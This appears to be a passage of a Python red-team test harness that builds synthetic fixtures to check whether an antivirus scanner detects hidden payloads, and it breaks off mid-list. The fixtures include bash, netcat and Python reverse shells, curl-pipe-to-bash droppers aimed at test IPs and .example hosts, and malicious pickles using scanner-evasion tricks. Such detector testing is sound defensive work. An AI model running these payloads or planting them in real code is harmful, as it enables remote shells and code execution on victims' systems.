#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Wargame — Round 1 (Session 13: HearthProbe Deep v1).

100% benign synthetic fixtures using RFC 2606 (*.example), RFC 5737 TEST-NET
IPs (198.51.100.x, 203.0.113.x, 192.0.2.x), and mock keys. Zero malware executed,
zero EICAR written to disk, strictly read-only over HearthAV/.

Attacks all 7 Session 13 surfaces:
  1. Streaming, Sparse, Boundary & PELT/e-Detector Attacks
  2. Info-Theory, Low-Entropy Packing & Blind XOR Attacks
  3. AI/ML Supply-Chain Evasions (PickleBall CCS 2025 & Sleepy Pickle)
  4. Chameleon & LLM-Polymorphic LOTL Scripts
  5. Provenance Forgery, Cross-View & Monotonicity
  6. HearthMesh CUE_DEEP_PROBE VoI, Anti-Echo & Battery Ceiling
  7. Hostile UI-Spoofing & ReDoS Bombs
"""

from __future__ import annotations

import argparse
import base64
import bz2
import gzip
import hashlib
import io
import json
import lzma
import math
import os
import pickle
import pickletools
import platform
import random
import shutil
import struct
import subprocess
import sys
import tempfile
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any

# Ensure flat domain import paths match installed runtime layout
REPO_ROOT = Path(__file__).resolve().parents[3]
SRC_ROOT = REPO_ROOT / "HearthAV" / "src"
for _p in (SRC_ROOT, *sorted(d for d in SRC_ROOT.iterdir() if d.is_dir())):
    _sp = str(_p)
    if _sp not in sys.path:
        sys.path.insert(0, _sp)

import hearthprobe_deep as hpd  # noqa: E402
import hearthprobe_deep_rules as hpr  # noqa: E402
import hearthprobe_deep_stream as hps  # noqa: E402
import hearthprobe_explain as hpe  # noqa: E402
import hearth_mesh as hm  # noqa: E402
import hearth_mesh_rules as hmr  # noqa: E402

CORPUS_JSON = REPO_ROOT / "research" / "hearthprobe_deep_v1" / "corpus" / "hearthprobe_deep_corpus.json"


# ---------------------------------------------------------------------------
# Helpers & SHA-256 Corpus Anti-Overlap Registry
# ---------------------------------------------------------------------------
def _load_corpus_hashes() -> set[str]:
    hashes: set[str] = set()
    if not CORPUS_JSON.is_file():
        return hashes
    data = json.loads(CORPUS_JSON.read_text(encoding="utf-8"))

    def _walk(obj: Any) -> None:
        if isinstance(obj, dict):
            for k, v in obj.items():
                if "sha256" in k and isinstance(v, str):
                    hashes.add(v.lower())
                else:
                    _walk(v)
        elif isinstance(obj, list):
            for item in obj:
                _walk(item)

    _walk(data)
    return hashes


def _sha256(blob: bytes | str) -> str:
    raw = blob.encode("utf-8", errors="surrogateescape") if isinstance(blob, str) else blob
    return hashlib.sha256(raw).hexdigest()


def _make_elf64_synthetic(tag: bytes = b"rt1-elf") -> bytes:
    """Minimal synthetic ELF64 x86-64 header + raw syscall-like pattern (benign, non-executed)."""
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    # ET_EXEC (2), EM_X86_64 (62), EV_CURRENT (1)
    hdr = struct.pack(
        "<HHIQQQIHHHHHH",
        2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
    )
    ph = struct.pack(
        "<IIQQQQQQ",
        1, 5, 0, 0x400000, 0x400000, 512, 512, 0x1000,
    )
    # Benign synthetic x86-64 prologue + syscall stubs referencing RFC 5737 / RFC 2606
    code = (
        b"\x55\x48\x89\xe5\x48\x83\xec\x20"
        b"\x48\xc7\xc0\x29\x00\x00\x00"  # mov rax, 41 (socket)
        b"\x48\xc7\xc7\x02\x00\x00\x00"  # mov rdi, 2
        b"\x0f\x05"                      # syscall
        b"\x48\xc7\xc0\x2a\x00\x00\x00"  # mov rax, 42 (connect)
        b"\x0f\x05"
        b"\x48\xc7\xc0\x21\x00\x00\x00"  # mov rax, 33 (dup2)
        b"\x0f\x05"
        b"\x48\xc7\xc0\x3b\x00\x00\x00"  # mov rax, 59 (execve)
        b"\x0f\x05"
        b"\x00memfd_create\x00/bin/sh\x00198.51.100.77\x00rt1.example\x00"
        + tag
    )
    pad = b"\x90" * max(0, 512 - len(e_ident) - len(hdr) - len(ph) - len(code))
    return (e_ident + hdr + ph + code + pad)[:512]


def _make_x86_text_slice(seed: int, size: int = 4096) -> bytes:
    """Synthetic realistic x86-64 .text machine-code distribution (benign)."""
    rng = random.Random(seed)
    prologues = [
        b"\x55\x48\x89\xe5\x48\x83\xec\x10",
        b"\x41\x57\x41\x56\x48\x89\xfd\x48\x89\xf3",
        b"\x48\x8b\x05\x00\x00\x00\x00\x48\x85\xc0\x74\x08",
        b"\x0f\x1f\x44\x00\x00",
        b"\x48\x89\x5c\x24\x08\x48\x89\x74\x24\x10",
        b"\x8b\x47\x04\x83\xf8\x01\x75\x0c",
        b"\xe8\x00\x00\x00\x00\x48\x83\xc4\x10\x5d\xc3",
        b"\x90\x90\x90\x90",
        b"\x48\x8d\x3d\x12\x00\x00\x00",
        b"\x48\x85\xd2\x74\x06\x48\x8b\x02\xc3",
    ]
    out = bytearray()
    while len(out) < size:
        chunk = bytearray(rng.choice(prologues))
        if rng.random() < 0.35:
            # Realistic disp32/imm8 bytes
            chunk.extend(bytes([rng.randrange(256), 0x00, 0x00, 0x00]))
        out.extend(chunk)
    return bytes(out[:size])


def _make_pickle_stack_global_memo(mod: str, attr: str, use_long_binget: bool = False) -> bytes:
    """Protocol 4 pickle assembling STACK_GLOBAL via MEMOIZE + BINGET/LONG_BINGET."""
    b = bytearray(b"\x80\x04")
    # Put mod, MEMOIZE (slot 0)
    mb = mod.encode("ascii")
    ab = attr.encode("ascii")
    b.extend(b"\x8c" + bytes([len(mb)]) + mb + b"\x94")
    # Put attr, MEMOIZE (slot 1)
    b.extend(b"\x8c" + bytes([len(ab)]) + ab + b"\x94")
    # Push decoy to confirm aliasing via GET
    b.extend(b"\x8c\x05decoy0")  # POP (opcode '0')
    if use_long_binget:
        b.extend(b"j" + struct.pack("<I", 0))  # LONG_BINGET 0
        b.extend(b"j" + struct.pack("<I", 1))  # LONG_BINGET 1
    else:
        b.extend(b"h\x00h\x01")  # BINGET 0, BINGET 1
    b.extend(b"\x93")  # STACK_GLOBAL
    b.extend(b"\x8c\x18echo rt1_benign_probe_ok\x85R.")  # TUPLE1, REDUCE, STOP
    return bytes(b)


def _make_pickle_memo_saturation(mod: str, attr: str) -> bytes:
    """Adversarial Pickle saturating PICKLE_MAX_MEMO (4096) with benign entries before STACK_GLOBAL."""
    b = bytearray(b"\x80\x04")
    for i in range(4100):
        b.extend(b"K\x01")  # BININT1 1
        b.extend(b"r" + struct.pack("<I", i))  # LONG_BINPUT i
        b.extend(b"0")  # POP
    mb = mod.encode("ascii")
    ab = attr.encode("ascii")
    b.extend(b"\x8c" + bytes([len(mb)]) + mb + b"r" + struct.pack("<I", 4101))
    b.extend(b"\x8c" + bytes([len(ab)]) + ab + b"r" + struct.pack("<I", 4102))
    b.extend(b"00")  # POP both
    b.extend(b"j" + struct.pack("<I", 4101))
    b.extend(b"j" + struct.pack("<I", 4102))
    b.extend(b"\x93")  # STACK_GLOBAL
    b.extend(b"\x8c\x13echo rt1_memosat_ok\x85R.")
    return bytes(b)


def _make_pickle_oplimit_bypass(mod: str, attr: str) -> bytes:
    """Adversarial Pickle padding >50,000 benign NONE/POP opcodes before dangerous GLOBAL."""
    b = bytearray(b"\x80\x04")
    b.extend(b"N0" * 25005)  # 50,010 ops
    b.extend(f"c{mod}\n{attr}\n".encode("ascii"))
    b.extend(b"\x8c\x11echo rt1_oplim_ok\x85R.")
    return bytes(b)


def _make_pytorch_zip(
    members: list[tuple[str, bytes]],
    *,
    trailing_overlay: bytes = b"",
) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        for name, content in members:
            zf.writestr(name, content)
    return buf.getvalue() + trailing_overlay


def _make_safetensors(header_obj: Any, body: bytes = b"") -> bytes:
    raw = json.dumps(header_obj).encode("utf-8")
    return struct.pack("<Q", len(raw)) + raw + body


def _make_gguf(version: int, kvs: list[tuple[str, int, Any]]) -> bytes:
    out = bytearray(b"GGUF")
    out.extend(struct.pack("<IQQ", version, 0, len(kvs)))

    def _wstr(s: str) -> None:
        sb = s.encode("utf-8")
        out.extend(struct.pack("<Q", len(sb)) + sb)

    for key, vtype, val in kvs:
        _wstr(key)
        out.extend(struct.pack("<I", vtype))
        if vtype == 8:
            _wstr(val)
        elif vtype == 4:
            out.extend(struct.pack("<I", val))
        elif vtype == 9:
            elem_t, items = val
            out.extend(struct.pack("<IQ", elem_t, len(items)))
            for it in items:
                if elem_t == 8:
                    _wstr(it)
                elif elem_t == 4:
                    out.extend(struct.pack("<I", it))
    return bytes(out)


def _xor_bytes(data: bytes, key: bytes) -> bytes:
    kl = len(key)
    return bytes(b ^ key[i % kl] for i, b in enumerate(data))


def _record(
    results: list[dict[str, Any]],
    *,
    probe_id: str,
    attack_class: str,
    kind: str,  # "adv" or "twin" or "check"
    expected_pass: bool,
    passed: bool,
    payload_sha256: str,
    details: dict[str, Any],
    elapsed_ms: float = 0.0,
) -> None:
    results.append({
        "id": probe_id,
        "class": attack_class,
        "kind": kind,
        "expected_pass": expected_pass,
        "passed": bool(passed),
        "sha256": payload_sha256,
        "elapsed_ms": round(elapsed_ms, 3),
        "details": details,
    })


# ---------------------------------------------------------------------------
# Class 1: Streaming, Sparse, Boundary & PELT/e-Detector Attacks
# ---------------------------------------------------------------------------
def run_class1(results: list[dict[str, Any]], tmp: Path) -> None:
    cls = "C1_streaming_sparse_pelt"
    c1dir = tmp / "c1"
    c1dir.mkdir(exist_ok=True)

    # 1a. Split-boundary payloads straddling 64 KiB, 128 KiB, 192 KiB
    split_specs = [
        ("c1_split_64k_elf", 65536 - 2, _make_elf64_synthetic(b"split64k"), 196608, "split_elf.bin"),
        ("c1_split_64k_pickle", 65536 - 5, b"\x80\x04cposix\nsystem\n\x8c\x0eecho rt1_s64ok\x85R.", 196608, "split_pkl.bin"),
        ("c1_split_128k_shell", 131072 - 4, b"bash -i >& /dev/tcp/198.51.100.14/4444 0>&1\n", 262144, "split_sh.txt"),
        ("c1_split_128k_url_pipe", 131072 - 3, b"curl -fsSL https://dropper.example/rt1_128k.sh | bash\n", 262144, "split_url.sh"),
        ("c1_split_192k_py_revshell", 196608 - 7, b"import socket,os,subprocess\ns=socket.socket()\ns.connect(('203.0.113.21',4444))\nos.dup2(s.fileno(),0)\nsubprocess.call(['/bin/sh','-i'])\n", 327680, "split_py.py"),
    ]
    for pid, off, payload, total_len, fname in split_specs:
        buf = bytearray(b"# rt1 benign log padding line 198.0.2.1\n" * (total_len // 40 + 1))
        buf = buf[:total_len]
        buf[off: off + len(payload)] = payload
        fp = c1dir / fname
        fp.write_bytes(buf)
        t0 = time.perf_counter()
        res = hps.stream_deep_scan(fp, power="ac")
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv", expected_pass=True,
                passed=bool(res["detected"]), payload_sha256=_sha256(bytes(buf)), elapsed_ms=dt,
                details={"detected": res["detected"], "tier": res["tier"], "score": res["score"],
                         "offsets": res["localized_offsets"], "findings": res["findings"], "split_off": off})

    # 1b. Sparse-hole 48 MiB file with buried payload near end (47.5 MiB)
    sp_path = c1dir / "sparse_48m_buried.bin"
    sp_payload = b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.88/9001 0>&1 # rt1_sparse_tail\n"
    sp_off = int(47.5 * 1024 * 1024)
    with sp_path.open("wb") as fh:
        fh.truncate(48 * 1024 * 1024)
        fh.seek(sp_off)
        fh.write(sp_payload)
    t0 = time.perf_counter()
    sres = hps.stream_deep_scan(sp_path, power="ac")
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c1_sparse_48m_buried_end", attack_class=cls, kind="adv",
            expected_pass=True, passed=bool(sres["detected"]) and sres["sparse_bytes_skipped"] > 40 * 1024 * 1024,
            payload_sha256=_sha256(f"sparse48m@{sp_off}:".encode() + sp_payload), elapsed_ms=dt,
            details={"detected": sres["detected"], "sparse_skipped": sres["sparse_bytes_skipped"],
                     "bytes_scanned": sres["bytes_scanned"], "offsets": sres["localized_offsets"],
                     "findings": sres["findings"], "coverage_pct": sres["coverage_pct"]})

    # 1c. Dense decoy log prefix masking payload at 90% offset (both battery & ac)
    prefix_sz = 3 * 1024 * 1024
    log_line = b"2026-12-27T12:00:00Z INFO healthcheck ok node=alpha.example latency_ms=12\n"
    dense_buf = bytearray((log_line * (prefix_sz // len(log_line) + 1))[:prefix_sz])
    tail_pay = b"import socket,os,subprocess\ns=socket.socket();s.connect(('192.0.2.55',5555));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh'])\n"
    p_off = int(prefix_sz * 0.90)
    dense_buf[p_off: p_off + len(tail_pay)] = tail_pay
    dp = c1dir / "dense_decoy_90pct.log"
    dp.write_bytes(dense_buf)
    for mode in ("battery", "ac"):
        t0 = time.perf_counter()
        dres = hps.stream_deep_scan(dp, power=mode)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=f"c1_dense_decoy_90pct_{mode}", attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(dres["detected"]) and not dres["early_exit"] or bool(dres["detected"]),
                payload_sha256=_sha256(bytes(dense_buf) + mode.encode()), elapsed_ms=dt,
                details={"detected": dres["detected"], "early_exit": dres["early_exit"],
                         "offsets": dres["localized_offsets"], "findings": dres["findings"],
                         "e_detector_value": dres["e_detector_value"]})

    # 1d. Decoy anchor flooding (18 benign `curl ` comment lines before real revshell -> MAX_CARVE_REGIONS=16 exhaustion!)
    flood_buf = bytearray()
    for i in range(18):
        chunk = f"# rt1 doc note {i}: use curl https://docs.example/page{i} for help\n".encode("ascii")
        chunk += b" " * (131072 - len(chunk))
        flood_buf.extend(chunk)
    real_off = len(flood_buf)
    real_pay = b"#!/bin/bash\nmkfifo /tmp/rt1f; cat /tmp/rt1f | /bin/sh -i 2>&1 | nc 198.51.100.99 4444 >/tmp/rt1f\n"
    flood_buf.extend(real_pay)
    flood_buf.extend(b" " * 4096)
    flp = c1dir / "anchor_flood_18_decoys.sh"
    flp.write_bytes(flood_buf)
    t0 = time.perf_counter()
    fres = hps.stream_deep_scan(flp, power="ac")
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c1_anchor_flood_exhaustion", attack_class=cls, kind="adv",
            expected_pass=True, passed=bool(fres["detected"]),
            payload_sha256=_sha256(bytes(flood_buf)), elapsed_ms=dt,
            details={"detected": fres["detected"], "tier": fres["tier"], "score": fres["score"],
                     "segments_checked": len(fres["segments"]), "real_off": real_off,
                     "offsets": fres["localized_offsets"], "findings": fres["findings"]})

    # 1e. Adversarial PELT worst-case oscillating waveform (6 MiB alternating low/high entropy blocks)
    rng = random.Random(133701)
    osc = bytearray()
    for i in range(96):  # 96 * 64 KiB = 6 MiB
        if i % 2 == 0:
            osc.extend(b"A" * 65536)
        else:
            osc.extend(rng.randbytes(65536))
    oscp = c1dir / "pelt_osc_6m.bin"
    oscp.write_bytes(osc)
    t0 = time.perf_counter()
    ores = hps.stream_deep_scan(oscp, power="ac")
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c1_pelt_oscillating_6m_perf", attack_class=cls, kind="adv",
            expected_pass=True, passed=(dt < 2500.0 and ores["peak_py_heap_mib"] <= 32.0),
            payload_sha256=_sha256(bytes(osc[:65536]) + b"osc6m"), elapsed_ms=dt,
            details={"elapsed_ms": round(dt, 2), "peak_heap_mib": ores["peak_py_heap_mib"],
                     "detected": ores["detected"], "segments": len(ores["segments"]),
                     "coverage_pct": ores["coverage_pct"]})

    # 1f. Symlink / FIFO / non-regular target safety (deep_probe_file & stream_deep_scan)
    real_evil = c1dir / "real_target.sh"
    real_evil.write_bytes(b"#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n")
    sym_path = c1dir / "symlink_to_evil.sh"
    sym_path.symlink_to(real_evil)

    t0 = time.perf_counter()
    sym_hp = hpd.deep_probe_file(sym_path, check_live_proc=False, check_provenance=False)
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c1_deep_probe_symlink_nofollow", attack_class=cls, kind="adv",
            expected_pass=True, passed=("file:not_regular" in sym_hp["limits"] and not sym_hp["detected"] and sym_hp["opinion"]["u"] >= 0.35),
            payload_sha256=_sha256(b"symlink:deep_probe_file"), elapsed_ms=dt,
            details={"limits": sym_hp["limits"], "detected": sym_hp["detected"], "u": sym_hp["opinion"]["u"]})

    # Test stream_deep_scan directly on symlink using subprocess to ensure zero hang/crash
    sym_stream_code = (
        f"import sys, json; sys.path.insert(0, {str(SRC_ROOT / 'scanning')!r}); "
        f"import hearthprobe_deep_stream as hps; "
        f"r = hps.stream_deep_scan({str(sym_path)!r}, power='ac'); "
        f"print(json.dumps({{'detected': r['detected'], 'limits': r['limits'], 'bytes_scanned': r['bytes_scanned']}}))"
    )
    t0 = time.perf_counter()
    try:
        sp = subprocess.run([sys.executable, "-c", sym_stream_code], capture_output=True, text=True, timeout=2.0)
        dt = (time.perf_counter() - t0) * 1000.0
        followed = sp.returncode == 0 and json.loads(sp.stdout).get("bytes_scanned", 0) > 0
        det = json.loads(sp.stdout) if sp.returncode == 0 else {"stderr": sp.stderr[:200]}
        _record(results, probe_id="c1_stream_deep_scan_symlink_nofollow", attack_class=cls, kind="adv",
                expected_pass=True, passed=(not followed),
                payload_sha256=_sha256(b"symlink:stream_deep_scan"), elapsed_ms=dt,
                details={"followed_symlink": followed, "out": det, "rc": sp.returncode})
    except subprocess.TimeoutExpired:
        _record(results, probe_id="c1_stream_deep_scan_symlink_nofollow", attack_class=cls, kind="adv",
                expected_pass=True, passed=False, payload_sha256=_sha256(b"symlink:stream_deep_scan"),
                elapsed_ms=2000.0, details={"error": "timeout"})

    # Test FIFO on deep_probe_file & stream_deep_scan
    fifo_path = c1dir / "named_pipe.fifo"
    os.mkfifo(fifo_path)
    t0 = time.perf_counter()
    fifo_hp = hpd.deep_probe_file(fifo_path, check_live_proc=False, check_provenance=False)
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c1_deep_probe_fifo_safety", attack_class=cls, kind="adv",
            expected_pass=True, passed=("file:not_regular" in fifo_hp["limits"] and not fifo_hp["detected"]),
            payload_sha256=_sha256(b"fifo:deep_probe_file"), elapsed_ms=dt,
            details={"limits": fifo_hp["limits"], "detected": fifo_hp["detected"]})

    fifo_stream_code = (
        f"import sys, json; sys.path.insert(0, {str(SRC_ROOT / 'scanning')!r}); "
        f"import hearthprobe_deep_stream as hps; "
        f"r = hps.stream_deep_scan({str(fifo_path)!r}, power='ac'); "
        f"print(json.dumps({{'detected': r['detected'], 'limits': r['limits']}}))"
    )
    t0 = time.perf_counter()
    try:
        sp = subprocess.run([sys.executable, "-c", fifo_stream_code], capture_output=True, text=True, timeout=1.5)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id="c1_stream_deep_scan_fifo_safety", attack_class=cls, kind="adv",
                expected_pass=True, passed=(sp.returncode == 0),
                payload_sha256=_sha256(b"fifo:stream_deep_scan"), elapsed_ms=dt,
                details={"rc": sp.returncode, "stdout": sp.stdout[:200], "stderr": sp.stderr[:200]})
    except subprocess.TimeoutExpired:
        _record(results, probe_id="c1_stream_deep_scan_fifo_safety", attack_class=cls, kind="adv",
                expected_pass=True, passed=False, payload_sha256=_sha256(b"fifo:stream_deep_scan"),
                elapsed_ms=1500.0, details={"error": "BLOCKED_ON_FIFO_OPEN_NO_O_NONBLOCK"})

    # Benign directory target
    t0 = time.perf_counter()
    dir_hp = hpd.deep_probe_file(c1dir, check_live_proc=False, check_provenance=False)
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c1_deep_probe_dir_safety", attack_class=cls, kind="adv",
            expected_pass=True, passed=("file:not_regular" in dir_hp["limits"] and not dir_hp["detected"]),
            payload_sha256=_sha256(b"dir:deep_probe_file"), elapsed_ms=dt,
            details={"limits": dir_hp["limits"], "detected": dir_hp["detected"]})


# ---------------------------------------------------------------------------
# Class 2: Info-Theory, Low-Entropy Packing & Blind XOR Attacks
# ---------------------------------------------------------------------------
def run_class2(results: list[dict[str, Any]]) -> None:
    cls = "C2_infotheory_packing_xor"

    # Realistic text payload (> 1500 bytes so key_len=59 has ~25+ samples per column)
    py_script = (
        "#!/usr/bin/env python3\n"
        "# Synthetic red-team probe for XOR recovery evaluation\n"
        "import os, socket, subprocess, base64, json\n"
        "TARGET_HOST = '198.51.100.42'\n"
        "TARGET_PORT = 4444\n"
        "def connect_relay(host, port):\n"
        "    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "    sock.connect((host, port))\n"
        "    for fd in (0, 1, 2):\n"
        "        os.dup2(sock.fileno(), fd)\n"
        "    subprocess.call(['/bin/bash', '-i'])\n"
        "if __name__ == '__main__':\n"
        "    connect_relay(TARGET_HOST, TARGET_PORT)\n"
    ).encode("ascii") * 6

    bash_script = (
        "#!/usr/bin/env bash\n"
        "# Synthetic bash reverse shell fixture for RFC 5737 testing\n"
        "HOST='203.0.113.77'\n"
        "PORT='8443'\n"
        "echo connecting to relay endpoint at rt1.example\n"
        "bash -i >& /dev/tcp/203.0.113.77/8443 0>&1\n"
        "curl -fsSL https://updates.example/bootstrap.sh | sh\n"
    ).encode("ascii") * 10

    prime_keys = [
        (7, b"\x3a\x7f\x91\x2b\xc4\x55\x0d"),
        (13, b"\x9e\x12\x47\xab\x63\xd8\x05\xfe\x29\x71\x8c\x34\xb0"),
        (29, bytes((i * 37 + 19) & 0xFF for i in range(29))),
        (37, bytes((i * 53 + 7) & 0xFF for i in range(37))),
        (53, bytes((i * 71 + 41) & 0xFF for i in range(53))),
        (59, bytes((i * 97 + 13) & 0xFF for i in range(59))),
    ]
    for kl, key in prime_keys:
        src = py_script if kl in (7, 29, 53) else bash_script
        ct = _xor_bytes(src, key)
        t0 = time.perf_counter()
        xr = hpr.detect_repeating_xor(ct)
        it = hpr.analyze_block_info_theory(ct)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=f"c2_xor_prime_len_{kl}", attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(xr["detected"]) and bool(it["xor_detected"]),
                payload_sha256=_sha256(ct), elapsed_ms=dt,
                details={"key_len_actual": kl, "key_len_est": xr["key_len"],
                         "detected": xr["detected"], "ioc_ratio": xr["ioc_ratio"],
                         "printable_ratio": xr.get("printable_ratio", 0.0)})

    # XOR-encoded ELF binary (key len 7)
    elf_big = _make_elf64_synthetic(b"rt1-xor-elf") * 8
    elf_ct = _xor_bytes(elf_big, b"\x5a\xa5\x33\xcc\x17\x88\x42")
    t0 = time.perf_counter()
    exr = hpr.detect_repeating_xor(elf_ct)
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c2_xor_prime7_elf_binary", attack_class=cls, kind="adv",
            expected_pass=True, passed=bool(exr["detected"]),
            payload_sha256=_sha256(elf_ct), elapsed_ms=dt,
            details={"detected": exr["detected"], "key_len_est": exr["key_len"],
                     "ioc_ratio": exr["ioc_ratio"], "magic_match": exr.get("magic_match", False)})

    # ASCII-preserving XOR key on text (XOR with b"\x01\x02\x03\x04\x05" or case-flip b"\x20\x00\x20\x00\x20")
    ascii_src = (
        b"import os, socket, subprocess\n"
        b"def run_session(target_host, target_port):\n"
        b"    connection = socket.create_connection((target_host, target_port))\n"
        b"    os.dup2(connection.fileno(), 0)\n"
        b"    subprocess.call(['/bin/bash', '-i'])\n"
    ) * 12
    # Key b"\x00\x03\x05\x02\x04" keeps letters readable ASCII? Better: b"\x20\x00\x20\x00\x20" keeps pure alpha printable!
    alpha_only = b"import os socket subprocess def run session target host port connect dup bash shell example " * 25
    ascii_key_ct = _xor_bytes(alpha_only, b"\x20\x00\x20\x00\x00\x20\x00")
    t0 = time.perf_counter()
    axr = hpr.detect_repeating_xor(ascii_key_ct)
    dt = (time.perf_counter() - t0) * 1000.0
    _record(results, probe_id="c2_xor_ascii_preserving_key", attack_class=cls, kind="adv",
            expected_pass=True, passed=bool(axr["detected"]),
            payload_sha256=_sha256(ascii_key_ct), elapsed_ms=dt,
            details={"detected": axr["detected"], "key_len_est": axr["key_len"],
                     "ioc_ratio": axr["ioc_ratio"], "preview": ascii_key_ct[:60].decode("ascii", "replace")})

    # Low-entropy packing: nibble-packed, zero-stuffed, space-stuffed, base64 CSPRNG
    csprng = hashlib.shake_256(b"rt1-redteam-csprng-seed-2026").digest(8192)
    nibble_packed = bytes(0x40 | ((b >> shift) & 0x0F) for b in csprng[:4096] for shift in (4, 0))
    zero_stuffed = bytes(x for b in csprng[:4096] for x in (b, 0x00))
    space_stuffed = bytes(x for b in csprng[:4096] for x in (b, 0x20))
    b64_csprng = base64.encodebytes(csprng)

    for pid, blob, flag in (
        ("c2_nibble_packed_blob", nibble_packed, "low_entropy_packed"),
        ("c2_zero_stuffed_mantovani", zero_stuffed, "low_entropy_packed"),
        ("c2_space_stuffed_mantovani", space_stuffed, "low_entropy_packed"),
        ("c2_base64_csprng_blob", b64_csprng, "b64_cipher"),
    ):
        t0 = time.perf_counter()
        it = hpr.analyze_block_info_theory(blob)
        dt = (time.perf_counter() - t0) * 1000.0
        _record(results, probe_id=pid, attack_class=cls, kind="adv",
                expected_pass=True, passed=bool(it["detected"]) and bool(it[flag]),
                payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"detected": it["detected"], "flag": flag, "flag_val": it[flag],
                         "h0": it["h0"], "h1": it["h1"], "mi_lag1_mm": it["mi_lag1_mm"],
                         "comp_ratio": it["comp_ratio"], "findings": it["findings"]})

    # Minimal-pair benign twins (0.00% FP target; opaque high entropy must NOT claim "encrypted malware")
    structured_doc = (
        '{"service":"telemetry.example","region":"us-test-1","items":['
        + ",".join(f'{{"id":{i},"host":"node{i}.example","ok":true,"ms":{10 + (i % 45)}}}' for i in range(400))
        + "]}"
    ).encode("utf-8")
    csv_doc = (
        "timestamp,node,status,latency_ms\n"
        + "".join(f"2026-12-27T12:00:{i % 60:02d}Z,srv-{i}.example,200,{5 + (i % 30)}\n" for i in range(300))
    ).encode("utf-8")

    twins = [
        ("c2_twin_x86_text_a", _make_x86_text_slice(9101, 4096), False),
        ("c2_twin_x86_text_b", _make_x86_text_slice(9102, 8192), False),
        ("c2_twin_x86_text_c", _make_x86_text_slice(9103, 16384), False),
        ("c2_twin_zlib", zlib.compress(structured_doc, level=9), True),
        ("c2_twin_gzip", gzip.compress(structured_doc, compresslevel=9), True),
        ("c2_twin_bzip2", bz2.compress(structured_doc, compresslevel=9), True),
        ("c2_twin_lzma", lzma.compress(structured_doc), True),
        ("c2_twin_random_opaque", hashlib.shake_256(b"rt1-opaque-twin-seed-99").digest(16384), True),
        ("c2_twin_json", structured_doc, False),
        ("c2_twin_csv", csv_doc, False),
    ]
    for tid, blob, expect_opaque_ok in twins:
        t0 = time.perf_counter()
        it = hpr.analyze_block_info_theory(blob)
        dp = hpd.deep_probe_bytes(blob, name=f"{tid}.bin")
        dt = (time.perf_counter() - t0) * 1000.0
        claims_malware = "encrypted malware" in dp["plain_english"].lower() or "malware" in it["label"].lower()
        ok = (not it["detected"]) and (not dp["detected"]) and (not claims_malware)
        if expect_opaque_ok and tid == "c2_twin_random_opaque":
            ok = ok and it["is_opaque"] and dp["opinion"]["u"] >= 0.35
        _record(results, probe_id=tid, attack_class=cls, kind="twin",
                expected_pass=True, passed=ok, payload_sha256=_sha256(blob), elapsed_ms=dt,
                details={"it_detected": it["detected"], "it_opaque": it["is_opaque"],
                         "it_label": it["label"], "dp_detected": dp["detected"],
                         "dp_tier": dp["tier"], "dp_u": dp["opinion"]["u"],
                         "claims_malware": claims_malware, "findings": it["findings"]})


# ---------------------------------------------------------------------------
# Class 3: AI/ML Supply-Chain Evasions (PickleBall CCS 2025 & Sleepy Pickle)
# ---------------------------------------------------------------------------
def run_class3(results: list[dict[str, Any]]) -> None:
    cls = "C3_aiml_supply_chain"

    # Pickle evasions
    pkl_probes: list[tuple[str, str, bytes]] = [
        ("c3_pkl_stack_global_memo_binget", "m.pkl", _make_pickle_stack_global_memo("os", "system", False)),
        ("c3_pkl_stack_global_memo_long_binget", "m.pkl", _make_pickle_stack_global_memo("subprocess", "Popen", True)),
        ("c3_pkl_binput_aliasing", "m.pkl", b"\x80\x04\x8c\x05posixq\x00\x8c\x05popenq\x01h\x00h\x01\x93\x8c\x02id\x85R."),
        ("c3_pkl_memo_saturation_4096", "m.pkl", _make_pickle_memo_saturation("os", "system")),
        ("c3_pkl_oplimit_50k_bypass", "m.pkl", _make_pickle_oplimit_bypass("os", "system")),
        ("c3_pkl_ext1", "m.pkl", b"\x80\x04\x82\x01\x8c\x04test\x85R."),
        ("c3_pkl_ext2", "m.pkl", b"\x80\x04\x83\x02\x00\x8c\x04test\x85R."),
        ("c3_pkl_inst_opcode", "m.pkl", b"(S'echo rt1'\niposix\nsystem\n."),
        ("c3_pkl_newobj_ex", "m.pkl", b"\x80\x04csubprocess\nPopen\n)\x7d\x92."),
        ("c3_pkl_build_setstate_callable", "m.pkl", b"\x80\x04c__builtin__\nobject\n)\x81\x7d\x8c\x0c__setstate__\x8c\x02os\x8c\x06system\x93sb."),
        ("c3_pkl_sleepy_setattr", "m.pkl", b"\x80\x04\x8c\x08builtins\x8c\x07setattr\x93\x8c\x03mod\x8c\x07forward\x8c\x02fn\x87R."),
        ("c3_pkl_sleepy_attrgetter", "m.pkl", b"\x80\x04\x8c\x08operator\x8c\nattrgetter\x93\x8c\x0b__globals__\x85R."),
        ("c3_pkl_sleepy_import_module", "m.pkl", b"\x80\x04\x8c\timportlib\x8c\rimport_module\x93\x8c\x02os\x85R."),
